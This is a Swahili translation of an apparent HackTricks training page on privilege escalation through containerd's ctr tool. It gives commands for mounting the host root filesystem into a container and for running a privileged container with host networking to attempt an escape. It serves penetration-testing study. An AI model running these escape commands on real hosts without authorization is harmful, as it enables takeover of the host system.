# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Kuongezeka kwa Haki za Mtumiaji kupitia Containerd (ctr)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za msingi

Tembelea kiungo kifuatacho ili ujifunze **mahali `containerd` na `ctr` zinapopatikana katika mpangilio wa kontena**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Ukigundua kuwa seva pangishi ina amri ya `ctr`, CLI asilia inayokuja pamoja na containerd:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Unaweza kuorodhesha picha zinazojulikana kwa containerd:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Kisha **endesha mojawapo ya picha hizo huku mzizi wa seva pangishi ukiunganishwa kwa njia ya bind mount kwa kujirudia kwenye mzizi wa kontena**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Endesha kontena katika hali ya upendeleo na ujaribu kutoroka.\
Unaweza kuendesha kontena lenye upendeleo kwa kutumia mtandao wa seva pangishi kama ifuatavyo:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` huipa mchakato uwezo wa Linux unaotumika wa mpigaji amri na kuondoa vidhibiti kadhaa vya utengaji, lakini kutoroka kunategemea mazingira; tumia mbinu zilizotajwa katika ukurasa ufuatao kujaribu kutoroka:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuanza kutumia containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Utekelezaji wa amri ya picha za ctr](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Utekelezaji wa amri ya ctr run](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Hati za kernel ya Linux kuhusu miti midogo inayoshirikiwa](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [Kifurushi cha OCI cha containerd: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [Alama za amri ya `ctr` ya containerd](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
